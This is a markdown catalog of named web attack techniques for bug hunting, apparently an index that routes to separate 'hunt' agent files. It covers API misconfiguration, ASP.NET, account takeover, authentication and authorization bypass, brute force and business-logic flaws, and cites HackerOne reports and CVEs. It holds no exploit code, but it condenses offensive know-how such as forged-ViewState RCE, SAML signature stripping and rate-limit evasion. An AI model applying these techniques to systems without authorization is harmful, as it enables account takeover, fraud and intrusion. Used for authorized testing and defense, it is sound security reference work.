# Techniques Catalog

Title-driven dispatch catalog. One `##` section per vuln class; each row is a specific,
named technique with an observable trigger. Routing metadata only — mechanics live in the
hunt agent files. Generic class testing gets no row.

Row schema: `Technique | Applies-when | Hunt file → section | IDs`

---

## API Misconfig

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Leaked API key live validation & scope test | API key literal found in repo/CI/bundle/archive/mobile AND key still authenticates provider API | hunt-api-misconfig.md → Payload & Detection Patterns | H1 #1047125, #716292, #1094151 |
| RRE backward entitlement trace | product protects digital asset (stream/download/license); public metadata APIs return next-hop resource IDs without auth | hunt-api-misconfig.md → Step-by-Step Hunting Methodology | — |
| Mass assignment of recovery anchor → ATO | profile/update endpoint applies client-supplied email/phone without re-auth or confirmation | hunt-api-misconfig.md → Real Impact Examples | H1 #3766455 |
| BOLA object-substitution sweep | path- or body-parameterized object ID endpoints; sibling routes check ownership, target route does not | hunt-api-misconfig.md → Step-by-Step Hunting Methodology | H1 #1848176, #1695454 |
| Param-dropping oracle | update endpoint with object id param; removing all fields except id renders object view with embedded secrets | hunt-api-misconfig.md → Bypass Techniques | H1 #1695454 |
| OAuth code/refresh race | OAuth /oauth/token accepts same single-use code or refresh_token on parallel requests | hunt-api-misconfig.md → Payload & Detection Patterns | H1 #55140, #57603 |
| HMAC/signature not bound to intent | HMAC/signature pre-image omits method, path, or body; or replay-cache window shorter than clock skew | hunt-api-misconfig.md → Payload & Detection Patterns | H1 #3670955, #425314 |
| OTP-in-response | OTP/verification-request API response body contains the code it just generated | hunt-api-misconfig.md → Payload & Detection Patterns | H1 #2633888 |
| HTTP verb tampering / method-flip | resource where UI offers only create+delete accepts PATCH/PUT; or _method override forces write verbs | hunt-api-misconfig.md → Payload & Detection Patterns | H1 #2149124 |
| CSRF-token path-boundary bypass | CSRF token check bound to exact path extension; same route without .json/.html skips the check; or GET performs state change | hunt-api-misconfig.md → Bypass Techniques | H1 #95555, #223333 |
| UI-vs-API authorization parity gap | UI blocks a role/page; equivalent API route returns the data to a minimal-role account | hunt-api-misconfig.md → Disclosed Report Citations | H1 #1168528, #962604 |
| Account-state enforcement bypass | banned/deactivated/expired-password account's pre-issued API token still returns data on REST/GraphQL path | hunt-api-misconfig.md → Bypass Techniques | H1 #1577940, #1285226, #2081930 |
| Mailbox/SMS bomb via unthrottled send endpoints | verification-email, OTP/SMS-trigger, password-reset, mail-test, invite, or request-money endpoints accept repeated sends with no 429 | hunt-api-misconfig.md → Payload & Detection Patterns | H1 #221948, #64963 |
| Self-service key-issuance flag flip | signup POST body accepts verify_email/verify_phone/approval booleans that mint working keys for unverified identities | hunt-api-misconfig.md → Common Root Causes | H1 #266449 |
| Cross-org invite/role elevation | invite/role endpoint trusts organization or tenant id in body; caller role checked only for own org | hunt-api-misconfig.md → Real Impact Examples | H1 #835005 |
| Scope-revocation side-effect re-test | API scope/permission revoked but webhooks/subscriptions created under it keep firing and vanish from listings | hunt-api-misconfig.md → Bypass Techniques | H1 #227230 |
| Integration base_url swap → token exfil | integration/webhook update mutation accepts attacker-controlled base_url; re-trigger sends API token to attacker | hunt-api-misconfig.md → Disclosed Report Citations | H1 #1161141 |
| ActivityPub keyId origin spoof → impersonation | ActivityPub/webhook signature verifier fetches pubkey from keyId URL without validating actor origin | hunt-api-misconfig.md → Disclosed Report Citations | H1 #461308 |
| Spec-documented anti-abuse param flip | public Swagger/OpenAPI documents parameters that disable IP or rate anti-abuse controls | hunt-api-misconfig.md → Disclosed Report Citations | H1 #142569 |
| Alternate host/region subdomain skips key enforcement | country/region alternate subdomain of API host serves data without key while apex enforces | hunt-api-misconfig.md → Bypass Techniques | H1 #284963 |
| Sensitive page missing Cache-Control: no-store | API settings/key pages lack Cache-Control: no-store; back button after logout re-renders secrets | hunt-api-misconfig.md → Common Root Causes | H1 #231805 |
| Credentials in URL query → Referer leak | credentials placed in URL query params; third-party asset hosts receive them via Referer | hunt-api-misconfig.md → Common Root Causes | H1 #541760 |
| Unprotected implicit broadcast token theft | Android app passes access_token/cookies via implicit broadcast any installed app can receive | hunt-api-misconfig.md → Disclosed Report Citations | H1 #56002 |
| Pre-signed upload response leaks cloud creds | pre-signed upload API response includes cloud credential material (access-key-id, policy, signature); bucket has no per-user quota | hunt-api-misconfig.md → Disclosed Report Citations | H1 #764243 |

---

## ASP.NET

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| machineKey exposure → forged ViewState RCE | static/leaked/sample/hardcoded validationKey+decryptionKey (product config, sample configs, backups); __VIEWSTATE present | hunt-aspnet.md → Payload & Detection Patterns | CVE-2020-0688, CVE-2025-53690, CVE-2026-5426, H1 #1391576 |
| Telerik RadAsyncUpload rauPostData BinaryFormatter RCE | Telerik.Web.UI.WebResource.axd?type=rau reachable; rauPostData accepted as base64 BinaryFormatter | hunt-aspnet.md → Payload & Detection Patterns | CVE-2019-18935, H1 #838196 |
| Sitecore ThumbnailsAccessToken BinaryFormatter RCE | /Sitecore/Resources/Media/* routes present; ThumbnailsAccessToken header consumed | hunt-aspnet.md → Payload & Detection Patterns | CVE-2025-27218, H1 #3090123 |
| DNN DNNPersonalization cookie deserialization RCE | DotNetNuke host; DNNPersonalization cookie processed on built-in 404 page | hunt-aspnet.md → Payload & Detection Patterns | CVE-2017-9822, H1 #2762119 |
| trace.axd / elmah.axd unauthenticated disclosure | /trace.axd or /elmah.axd returns 200 without auth; traces/error logs expose SQL/cookies/paths | hunt-aspnet.md → Step-by-Step Hunting Methodology | CVE-2025-54459, H1 #962753, #1139340 |
| Padding-oracle machineKey recovery | error-class split between padding failure and MAC failure on encrypted state or anti-forgery tokens | hunt-aspnet.md → Step-by-Step Hunting Methodology | CVE-2010-3332 |
| customErrors YSOD stack/path leak | malformed ViewState/bad culture triggers YSOD with stack trace and physical paths from non-local client | hunt-aspnet.md → Real Impact Examples | WSTG-ERRH-01 |
| Request Validation dual-parser bypass → XSS | validateRequest=true; filter-parse and browser-parse disagree on <~// or Unicode over-encoded sequences in server-rendered output | hunt-aspnet.md → Payload & Detection Patterns | CVE-2008-3842, CVE-2008-3843 |
| __EVENTVALIDATION tampering | enableEventValidation=false; __EVENTTARGET/__EVENTARGUMENT replay or alter invokes handlers not reachable in UI | hunt-aspnet.md → Step-by-Step Hunting Methodology | — |
| MVC View Engine search-pattern RCE | MVC app with RazorViewEngine/WebFormViewEngine + file-write primitive accepting FileName/Path + IIS requestFiltering extension allowlist; write .cshtml to ViewEngine search-order path; GET /Controller/Action (empty extension) compiles it | hunt-aspnet.md → Step-by-Step Hunting Methodology | Diyan Apostolov (fsi) public research |

---

## ATO

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Reset-session parameter swap (0-click) | reset flow passes session/JWT/device params between steps; attacker substitutes own values with victim's leaked from same endpoint | hunt-ato.md → Step-by-Step Hunting Methodology | H1 #2831902 |
| Email-array injection in forgot-password | forgot-password accepts email as array; both addresses receive the same reset token | hunt-ato.md → Payload & Detection Patterns | H1 #1175081 |
| Reset token replay / non-invalidation | token still valid after use, after email change, or after a newer token is issued | hunt-ato.md → Step-by-Step Hunting Methodology | H1 #22203, #1004536 |
| Temp password / token in reset response | forgot-password response body contains token or temp password instead of email-only delivery | hunt-ato.md → Attack Surface Signals | H1 #2194928 |
| Reset link Host Header Poisoning | reset request honors attacker Host header; emailed link points at attacker host | hunt-ato.md → Common Root Causes | H1 #1108874 |
| Email change without re-auth | email/phone/password change endpoint trusts email field or skips current-password and notification | hunt-ato.md → Crown Jewel Targets | H1 #292673, #1058015, #147203 |
| Email identity-collision (trailing space / char trim) | trailing space, {<>} trim, or case variant passes uniqueness check and collides with victim address | hunt-ato.md → Bypass Techniques | H1 #273647, #781281 |
| OAuth state null-byte CSRF bypass | OAuth state parameter accepts %00 suffix that truncates the CSRF binding | hunt-ato.md → Bypass Techniques | H1 #1046630 |
| OAuth path-only callback + open-redirect traversal | callback_url accepts path-only value; traverses into open redirect preserving token in fragment | hunt-ato.md → Bypass Techniques | H1 #110293 |
| Trusted redirect subdomain reflects HTML → token exfil | whitelisted OAuth redirect subdomain renders redirect_url unescaped | hunt-ato.md → Real Impact Examples | H1 #3081691 |
| Triple-slash open redirect → OAuth token delivery | https://host///attacker.com style redirect chained with OAuth redirectUrl/callbackUrl | hunt-ato.md → Bypass Techniques | H1 #905607 |
| Regex-metachar origin bypass | origin check uses .search() or unescaped-dot regex; lookalike registered domain passes allowlist | hunt-ato.md → Bypass Techniques | H1 #129873, #3723458 |
| OAuth pre-registration / unverified email identity | signup/onboarding accepts email without verification; victim's later OAuth login or registration lands attacker in victim account | hunt-ato.md → Common Root Causes | H1 #1074047, #1679734, #671406 |
| Social-link replacement via unbound shareable link | import/link-photos style shareable link not bound to initiating user; victim re-links to attacker's social identity | hunt-ato.md → Disclosed Report Citations | H1 #121827 |
| Session cookie = numeric user ID | session cookie directly encodes user ID; setting victim ID grants their session | hunt-ato.md → Payload & Detection Patterns | H1 #215859 |
| Pre-auth session-token duplication | session-creation endpoint returns the same token for the same phone/identifier on repeat calls | hunt-ato.md → Payload & Detection Patterns | H1 #1245762 |
| Cache deception session leak | cacheable extension (.css/.jpeg) on user page caches session cookie or CSRF material | hunt-ato.md → Bypass Techniques | H1 #1698316, #260697 |
| CLTE request smuggling → session theft | space-before-colon Transfer-Encoding hides TE from frontend; desync makes next victim request hit attacker | hunt-ato.md → Bypass Techniques | H1 #737140 |
| Cancel-based 2FA reset | 2FA reset request; victim does not cancel within window; 2FA silently disables | hunt-ato.md → Bypass Techniques | H1 #2492631 |
| 2FA enrollment IDOR (client-supplied user ID) | /api/2fa link/verify accepts client-supplied user ID instead of session binding | hunt-ato.md → Payload & Detection Patterns | H1 #810880 |
| Blind NoSQLi on reset token | reset token or forgot-password email lookup accepts $regex/$ne operators; per-character oracle | hunt-ato.md → Payload & Detection Patterns | H1 #386807 |
| SCIM provisioning silent ATO | org admin can import victim, rewrite email, reset password with no victim notification | hunt-ato.md → Disclosed Report Citations | H1 #3178999 |
| ESI injection reading HttpOnly cookies | ESI/SSI parser evaluates $(HTTP_HEADER{Cookie}) or similar vars from request data | hunt-ato.md → Real Impact Examples | H1 #1073780 |
| Mobile magic-link / deep-link token theft | magic-link host has empty assetlinks.json or unverified deep link; app intercepts login URL token | hunt-ato.md → Disclosed Report Citations | H1 #855618 |
| Response-tampering auth bypass | login endpoint returns client-visible status boolean; flipping it client-side enters authenticated session | hunt-ato.md → Disclosed Report Citations | H1 #1490470 |
| Social-provider token not validated server-side | login accepts provider token (fb_token etc.) without verifying it with the provider | hunt-ato.md → Disclosed Report Citations | H1 #314808 |
| Knowledge-based recovery brute (SSAN / maiden name) | reset uses knowledge-based secrets with verbose exists/not-exists errors and no rate limit | hunt-ato.md → Disclosed Report Citations | H1 #2748003 |
| Reset hash disclosure via IDOR | low-priv user reads victim reset hash via user-info endpoint; hash completes forgot-password | hunt-ato.md → Disclosed Report Citations | H1 #842625 |

---

## Auth Bypass

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Legacy-protocol SSO bypass (XMLRPC / REST / legacy endpoints) | Custom-branded or SSO-enforced login + platform legacy endpoint reachable (WP xmlrpc, SP Authentication.asmx, Jira /rest/auth/1/session, OWA EWS, Tomcat manager…) accepting native credentials | hunt-auth-bypass.md → Legacy-Protocol Matrix | H1 #138869 |
| XMLRPC system.multicall mass credential stuffing | WP xmlrpc.php enabled; SSO/MFA enforced only on wp-login | hunt-auth-bypass.md → Bypass Techniques | H1 #138869 |
| SharePoint Authentication.asmx native-cred brute | SharePoint farm + custom-branded login; /_vti_bin/Authentication.asmx reachable anonymously | hunt-auth-bypass.md → Legacy-Protocol Matrix | - |
| SAML signature stripping / XSW | SAMLResponse accepted; SP signature validation weak, optional, or uses dual parsers | hunt-auth-bypass.md → Disclosed Report Citations | CVE-2025-25291/25292, CVE-2024-4985, H1 #2579939, #2475347, #223014 |
| SAML XML comment / NameID confusion | captured SAMLResponse modifiable before replay | hunt-auth-bypass.md → Payload & Detection Patterns | - |
| SAML cert-less provider registration | SAML service configurable at runtime; verifier early-returns when cert falsy | hunt-auth-bypass.md → Auth Bypass Tactical Matrix | H1 #1047635 |
| SAML audience-restriction / cross-IdP assertion reuse | multi-IdP org; audience or freshness not validated at SP | hunt-auth-bypass.md → Disclosed Report Citations | Slack SAML writeup (intothesymmetry) |
| SAML domain-binding control-char bypass | SAML-enforced org signup; domain compare normalises unicode/control chars | hunt-auth-bypass.md → Disclosed Report Citations | H1 #2101076 |
| JWT alg-confusion RS256→HS256 | RS256 verification public key published; verifier does not pin alg | hunt-auth-bypass.md → Disclosed Report Citations | H1 #1210502 |
| JWT audience claim not validated | multi-audience OIDC issuer; token minted for a different aud accepted | hunt-auth-bypass.md → Disclosed Report Citations | CVE-2023-22482, H1 #1889161 |
| Client-trusted auth-gate response forgery | step-up / re-auth / admin-login gate whose success decision is a client-read JSON boolean or flow_token | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #770905, #1490470, #1406471, #1040373, #1709881 |
| 302→login as only gate | protected route / controller gated solely by a redirect to login | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #2666323, #2061982 |
| NoSQL operator injection in auth handler | Mongo / Meteor login or session-token handler; $operator accepted on token/password param | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #1447619, #3564655, #1130751 |
| Forgeable non-keyed credential | token / cookie assembled from visible components with no server-side HMAC | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #496326, #134206, #3325179 |
| Verify primitive that doesn't authenticate | check uses file listing / reachability / config value instead of proof of possession | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #148151, #3749428, #3487952 |
| Identity from request params at OTP step | multi-step login re-derives user from request params before server-side challenge state | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #128085, #1245762, #810745 |
| Reset / OTP token lifecycle & entropy gap | stale reset link after email change; md5(uniqid)-class token entropy; 2FA code reuse across lifecycle; PHP magic-hash loose == | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #173483, #17474, #2543342, #26203, #710047, #67660, #1081986 |
| Auth state not cleared across boundaries | logout-replayable session; OTP verify/recovery no rate limit; lockout keyed to username only | hunt-auth-bypass.md → Wider Auth-Bug Class Inventory | H1 #18803, #22889, #202425, #3160210 |
| Duende BFF UserOrClient token-confusion | BFF YARP route marked TokenType.UserOrClient; client-credentials token broader scope than user token | hunt-auth-bypass.md → Duende BFF | CVE-2024-51987, CVE-2025-26620 |
| BFF cookie-domain wildcard session-fixation | BFF session cookie Domain=.parent domain; writable from a sibling / taken-over subdomain | hunt-auth-bypass.md → Duende BFF | - |
| CouchDB duplicate-key roles → _admin | CouchDB + JS validate_doc_update; authz decision lives in Erlang | hunt-auth-bypass.md → Parser Differentials | Max Justicz / OffensiveCon25 |
| Dual-Authorization JWT smuggling | K8s ingress and backend each parse a different Authorization header value | hunt-auth-bypass.md → Parser Differentials | - |
| YAML tag / duplicate-key parser split | Ruby or Python validator + Go consumer of the same YAML bytes | hunt-auth-bypass.md → Parser Differentials | CVE-2024-0402 |
| Go JSON case-insensitive last-match differential | Go proxy/authz hop in front of an exact-match downstream parser | hunt-auth-bypass.md → Parser Differentials | Trail of Bits research |
| Go json:"-,omitempty" tag-trap mass-assignment | Go API create/update handler; privilege field tagged json:"-,omitempty" | hunt-auth-bypass.md → Parser Differentials | Flipt #3658, langchaingo #1163 |
| JSON/YAML/XML polyglot → Vault format confusion | Go service re-parses a fetched third-party body with encoding/xml; Accept / content-type controllable | hunt-auth-bypass.md → Parser Differentials | CVE-2020-16250 |
| 403 header / path bypass | 403 on admin path; X-Original-URL / X-Rewrite-URL / path-suffix / encoding / case variants | hunt-auth-bypass.md → 403 / Forbidden Bypass Techniques | - |
| Sibling-route function-level authz gap | admin-family endpoints where most have middleware but a sibling (export/delete/reset) is missing it | hunt-auth-bypass.md → Function-Level Access Control | H1 TrustHub GraphQL (CVSS 8.7) |
| Cross-portal session / token reuse | partner / portal / staging subdomain sharing auth backend or cookie domain with admin | hunt-auth-bypass.md → Real Impact Examples | - |
| Typeahead / admin JSON richer-than-UI data | admin or typeahead API returns more data than UI under weaker auth | hunt-auth-bypass.md → Auth Bypass Tactical Matrix | Twitter #44980 |

---

## Authorization

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| UI-only restriction bypassed via direct API/URL | feature menu-hidden / button-disabled / permission-scoped in UI but direct URL, JSON variant, or alternate extension reaches it | hunt-authorization.md → Common Root Causes | H1 #123572, #946384, #1168528, #3577145, #3101858 |
| Execution-after-redirect (302→200) | gated page body rendered before the redirect fires; POST handlers run without session | hunt-authorization.md → Step-by-Step Hunting Methodology | H1 #1394910, #1397564, #1806387, #648222 |
| GraphQL wrong-scope / missing permission on sibling op | lesser-scoped staff can run a privileged mutation the UI never offers | hunt-authorization.md → Step-by-Step Hunting Methodology | H1 #1084892, #1466855, #960244, #1102652 |
| GraphQL field-level secret leak | low/zero-permission query returns staff PINs, API tokens, or financial fields | hunt-authorization.md → Step-by-Step Hunting Methodology | H1 #1091303, #724944, #700831 |
| Email-confirm change-before-confirm / old-address delivery | email changed pre-confirmation; confirmation link for the NEW address delivered to the OLD one | hunt-authorization.md → Disclosed Report Citations | H1 #791775 |
| Email-change race against confirmation | confirm / change pair with no DB transaction | hunt-authorization.md → Disclosed Report Citations | H1 #300305 |
| Verify-token leak in resend link | email-change or verify token reflected in a resend URL | hunt-authorization.md → Disclosed Report Citations | H1 #229619 |
| SCIM / OAuth email-verified claim without proof | SCIM provisioned accounts or OAuth authorize trusted as "verified" without ownership proof | hunt-authorization.md → Disclosed Report Citations | H1 #565883, #1018489 |
| Stale confirmation link after email removal | old confirmation link still valid after the address was removed or re-added | hunt-authorization.md → Disclosed Report Citations | H1 #223434 |
| Stale / revoked privilege replay | privileged request captured, then role removed / account demoted — replay still succeeds | hunt-authorization.md → Step-by-Step Hunting Methodology | H1 #21210, #100938, #55670, #700831 |
| OAuth auth-code replay post-revocation | app permission revoked; old authorization code re-exchanged for a fresh token | hunt-authorization.md → Step-by-Step Hunting Methodology | H1 #57603 |
| Double-invite ghost admin | same email invited twice into overlapping roles; membership row overwritten but old admin token survives | hunt-authorization.md → Real Impact Examples | H1 #1596663 |
| Register with victim email + accept Owner invite | signup accepts an unverified victim email, then an Owner invitation is accepted into that identity | hunt-authorization.md → Disclosed Report Citations | H1 #2885269 |
| Mass assignment registration priv-esc (user_type) | signup / update endpoint persists attacker-supplied role / admin / verified fields | hunt-authorization.md → Payload & Detection Patterns | H1 #796379, #403039, #501081 |
| Mass assignment whitelist bypass (duplicate / Unicode / array keys) | serializer whitelist present but bypassable via duplicate keys, Unicode norm, array / parent kv, create-vs-update | hunt-authorization.md → Bypass Techniques | - |
| Client-supplied authorization params | server builds admin / permission state from a client header, Referer, or flag param | hunt-authorization.md → Common Root Causes | H1 #343626, #31082, #308610, #3507241 |
| Default / shipped credentials | factory-default or commit-leaked admin credentials not rotated | hunt-authorization.md → Disclosed Report Citations | H1 #435457, #799898, #1397786, #107849 |
| SOAP admin methods without auth header | SOAP endpoint exposes admin operations to unauthenticated callers | hunt-authorization.md → Disclosed Report Citations | H1 #1026146 |
| Debug panel exposure (elmah / dwr / actuator / mw-config) | debug or installer endpoints reachable without auth | hunt-authorization.md → Disclosed Report Citations | H1 #2891449, #214800, #1714767, #2190808, #1804174 |
| APEX auto-admin session / page-management role grant | crafted or plain URL auto-creates an ADMIN session; page-management grants roles | hunt-authorization.md → Disclosed Report Citations | H1 #1991214, #2354136 |
| Staging / admin-host panel exposure | staging or admin subdomain fully accessible unauthenticated | hunt-authorization.md → Disclosed Report Citations | H1 #1394982, #1417288 |
| Cross-tenant object reference injection | stackId / subject_id / collection_id / org / account id not validated against the requester's tenant | hunt-authorization.md → Disclosed Report Citations | H1 #867052, #93004, #93921 |
| Invite-token id flip → ADMIN | low-security invite token; flipping the id grants elevated membership | hunt-authorization.md → Disclosed Report Citations | H1 #152067 |
| Path-prefix authorization on shared bundles | shared-file / bundle authorizes by path PREFIX; sibling files download | hunt-authorization.md → Disclosed Report Citations | H1 #214001 |
| Self-promote / final-admin-rule bypass | promote self to admin; org owner self-role-change; demote of last admin / owner not enforced | hunt-authorization.md → Common Root Causes | H1 #837018, #272570, #751299, #141629, #145745 |
| Token-principal privilege skew (bot outranks creator) | project / access token bot user inherits higher privilege than the creator owns | hunt-authorization.md → Disclosed Report Citations | H1 #1193062 |
| Impersonation session cookie takeover | admin impersonation session id copied from Active Sessions; stop-impersonating leaves attacker admin | hunt-authorization.md → Disclosed Report Citations | H1 #493324 |
| Reserved-UID user delete → arbitrary dir removal | group admin creates user with reserved UID then deletes it, removing privileged folders | hunt-authorization.md → Disclosed Report Citations | H1 #508493 |
| MR widget.json / scan-report unauth leak | merge-request widget or CI scanning report endpoints return data beyond project members | hunt-authorization.md → Payload & Detection Patterns | H1 #667408, #676976, #962462 |
| Predictable-token / sequential-id object leak | app-delivery URL, displayPost, or email+PIN endpoint keyed by guessable id or token | hunt-authorization.md → Disclosed Report Citations | H1 #848625, #921717, #1061736 |
| User-event subscription boundary leak | attacker subscribes to a victim's user events; private-project activity emailed to non-member | hunt-authorization.md → Disclosed Report Citations | H1 #502593 |
| Non-expiring OTP token online brute | login / phone token never expires; OTP response brute-forceable online | hunt-authorization.md → Disclosed Report Citations | H1 #766578 |
| Per-IP-only rate limit + proxy rotation | rate limit keyed only to IP; rotating proxies enables unlimited guessing | hunt-authorization.md → Disclosed Report Citations | H1 #819930 |
| GDPR / recovery via spoofable From header | account-deletion or recovery flow trusts a spoofable From: header with no identity proof | hunt-authorization.md → Disclosed Report Citations | H1 #928255 |
| Share-permission implied-delete propagation | reader + share re-share adds the delete bit; deletes owner files | hunt-authorization.md → Disclosed Report Citations | H1 #633245 |
| External storage mount name masking | non-privileged user creates a mount named like an admin share, masking the real one | hunt-authorization.md → Disclosed Report Citations | H1 #165229 |
| Missing Cache-Control private-page leak | private pages lack Cache-Control; Back button / history reveals content after sign-out | hunt-authorization.md → Disclosed Report Citations | H1 #407763 |
| One-shot permission gate re-trigger | first attempt 403; second attempt via popup or re-submit passes | hunt-authorization.md → Disclosed Report Citations | H1 #245340 |
| Edge-proxy prefix rewrite → internal route exposure | outer reverse proxy rewrites a public prefix onto internal service routes; prefix prepend reaches them | hunt-authorization.md → Bypass Techniques | CVE-2024-48950-class |
| Hard-coded S2S JWT secret forgery | static HS256 service-to-service secret in bytecode / JARs; optional auth header forgeable | hunt-authorization.md → Common Root Causes | CVE-2024-48952 |
| Bundled hidden internal superuser via near-duplicate endpoints | shipped S2S-only account; path-segment near-twins (auth/apikey vs apikey) confuse mint vs consume | hunt-authorization.md → Common Root Causes | CVE-2024-48950 |
| Webhook / feature permission asymmetry | create blocked but edit / delete / clone / import still allowed | hunt-authorization.md → Payload & Detection Patterns | - |

---

## Brute Force

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Trusted-header rate-limit key spoof | limiter keys on client-supplied X-Forwarded-For / X-Real-IP / CF-Connecting-IP / True-Client-IP without trusted-proxy strip | hunt-brute-force.md → Bypass Techniques | H1 #210417, CVE-2026-55501 |
| Distributed source / IPv6 subnet rotation | per-IP-only limit; attacker controls many sources or an IPv6 /64 | hunt-brute-force.md → Bypass Techniques | H1 #127844, #1007689 |
| Parallel race on non-atomic throttle counter | counter checked-then-incremented non-atomically; parallel burst passes | hunt-brute-force.md → Bypass Techniques | CVE-2023-32320, H1 #1918525 |
| GraphQL alias batching of auth attempts | GraphQL login / token mutation; aliases or batching carry N attempts in one HTTP request | hunt-brute-force.md → Payload & Detection Patterns | - |
| Identifier mutation rate-limit reset | per-account bucket keyed on email/username; %00, case, trailing dot, plus-addressing mint fresh keys | hunt-brute-force.md → Bypass Techniques | H1 #170310, CVE-2025-24806 |
| Cross-endpoint limit pivot | login locked but reset / OTP-verify / mobile twin / resend endpoint unthrottled | hunt-brute-force.md → Bypass Techniques | - |
| Success-path / conditional-password throttle skip | counter incremented only on invalid passwords; correct password passes after "limit exceeded" | hunt-brute-force.md → Bypass Techniques | H1 #708013 |
| CAPTCHA non-enforcement / token reuse | CAPTCHA only after N failures; counter spoofable or challenge token replayable | hunt-brute-force.md → Bypass Techniques | H1 #210417 |
| OTP verify-side code brute | 4–8 digit reset/2FA code endpoint with no limit; response-length or cookie oracle | hunt-brute-force.md → Real Impact Examples | H1 #1075827, CVE-2025-60424 |
| Login brute with session-cookie oracle | login allows many guesses; success distinguishable by session-cookie presence | hunt-brute-force.md → Real Impact Examples | H1 #3174778 |
| Password-reset send-side email bomb | password-reset initiation has no send limit | hunt-brute-force.md → Crown Jewel Targets | H1 #159497, #170310 |
| 2FA enrollment confirmation brute | email confirmationCode while setting up 2FA brute-forced; pre-ATO victim lockout | hunt-brute-force.md → Crown Jewel Targets | H1 #1394984 |
| 2FA timeout race under rapid incorrect attempts | two-step verification timeout / racy limit clears under rapid wrong codes | hunt-brute-force.md → Disclosed Report Citations | H1 #1747978 |
| WebDAV / Basic-auth surface without throttle | WebDAV path, admin VPN, or Basic-auth endpoint with no lockout / captcha / Retry-After | hunt-brute-force.md → Crown Jewel Targets | H1 #1278072, CVE-2023-54347 |
| Per-account lockout as victim DoS | aggressive per-account lockout with no OOB unlock | hunt-brute-force.md → Common Root Causes | H1 #127844 |

---

## Business Logic

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Pending-transfer non-locking double-spend | transfer/withdraw debits only at approval; no available-balance check against in-flight reservations | hunt-business-logic.md → Additional Business Logic Patterns | H1 #94925 |
| Credit-on-visibility not spendability | deposit/settlement engine credits an asset because it appears in a ledger view, not because it is spendable | hunt-business-logic.md → Additional Business Logic Patterns | H1 #417515 |
| Buy-cheaper-license-to-extend-expiry | license/entitlement merge takes max(expiry) and collapses seat count | hunt-business-logic.md → Additional Business Logic Patterns | H1 #2461737 |
| Checkout-time currency selection arbitrage | checkout accepts a client-chosen listed currency with fixed/stale rates | hunt-business-logic.md → Additional Business Logic Patterns | H1 #1691195 |
| Archived-price swap / cart-TOCTOU | price_id swap mid-checkout; missing price.active AND allowed_prices join | hunt-business-logic.md → Additional Business Logic Patterns | H1 #1328278 |
| Negative-quantity / fractional rounding mismatch | order total accepts negative qty, or ceil/floor applied asymmetrically to units vs billable | hunt-business-logic.md → Additional Business Logic Patterns | H1 #364843, #1446090 |
| Fee / gift-card race multi-redemption | accept-discount or redeem POST replayable in parallel; no idempotency key / row lock | hunt-business-logic.md → Disclosed Report Citations | H1 #1849626, #759247 |
| Signed-int wraparound on point/reputation counters | numeric ledger param driven to ±2,147,483,647 boundary | hunt-business-logic.md → Additional Business Logic Patterns | H1 #132057 |
| Resolve-reopen reputation farming | per-state award re-credits each resolve→duplicate→reopen→resolve cycle | hunt-business-logic.md → Payload & Detection Patterns | H1 #36211 |
| Moderation-report flood auto-delete | report/flags endpoint with no rate limit past an auto-delete/auto-ban threshold | hunt-business-logic.md → Additional Business Logic Patterns | H1 #1051734 |
| Empty-collection GET entitlement reset | client re-POSTs a GET "current selection/entitlement" list that can be emptied to reroll quota | hunt-business-logic.md → Additional Business Logic Patterns | H1 #672487 |
| Pre-reset session issuance | password-recovery link issues a session before the reset executes | hunt-business-logic.md → Additional Business Logic Patterns | H1 #809 |
| Account-recovery ladder ATO | add second email → self-verify → promote to primary → reset password, all without re-auth | hunt-business-logic.md → Real Impact Examples | H1 #223461 |
| OTP-to-self resource claim | claim/onboarding flow sends OTP to attacker phone and maps arbitrary resId to an unclaimed resource | hunt-business-logic.md → Additional Business Logic Patterns | H1 #1330529 |
| Omit-OTP fail-open | missing code/otp/token param (or token:null) treated as verified | hunt-business-logic.md → Payload & Detection Patterns | H1 #3255473 |
| Missing step-up on payout-method change | payout add/delete/change without password confirmation while email/password/disable require it | hunt-business-logic.md → Additional Business Logic Patterns | H1 #303299 |
| Reusable reset token + no change-notification | reset link valid across reissues; password/email change sends no notification | hunt-business-logic.md → Additional Business Logic Patterns | H1 #92251, #149027 |
| Mobile re-auth step-skip via deeplink | deeplink/Activity re-entry between hydration and biometric re-verification | hunt-business-logic.md → Additional Business Logic Patterns | H1 #637194 |
| Unadvertised HTTP-verb ACL bypass | role-restricted action bound to one verb (DELETE); PATCH/PUT on same path trusts body role fields | hunt-business-logic.md → Additional Business Logic Patterns | H1 #2149124 |
| Negative-object-shape guard skip + schedule-vs-exec TOCTOU | authz guard `return unless <boundary>` skips on unexpected object shape; permission checked at schedule not exec | hunt-business-logic.md → Additional Business Logic Patterns | H1 #689314 |
| Force-browse URL suffix restricted-record-state | append /edit, /posts, ?filter=spam to reach deleted/spam/private views | hunt-business-logic.md → Additional Business Logic Patterns | H1 #167846 |
| Cross-tenant session replay (gateway session token) | destructive/backup/plan-run request carries X-<gateway>-Session replayable on another org | hunt-business-logic.md → Additional Business Logic Patterns | H1 #1901713 |
| SSO tenant-boundary authz gap | after org-SSO (SAML/OIDC) login, per-tenant authorization weak or absent | hunt-business-logic.md → Additional Business Logic Patterns | H1 #442843 |
| Revoked-role grant persistence | role revoked but still-open session retains edit/trash/addability | hunt-business-logic.md → Additional Business Logic Patterns | H1 #833782 |
| Cookie-write endpoint HttpOnly bypass | endpoint sets any cookie from user params with no Referer check | hunt-business-logic.md → Additional Business Logic Patterns | H1 #534450 |
| Cookie-attribute injection from param | request param spliced into Set-Cookie attributes (domain, Max-Age, Path) | hunt-business-logic.md → Additional Business Logic Patterns | H1 #1005421 |
| Host-header password-reset poisoning | reset Location built from X-Forwarded-Host / Host | hunt-business-logic.md → Payload & Detection Patterns | H1 #888176 |
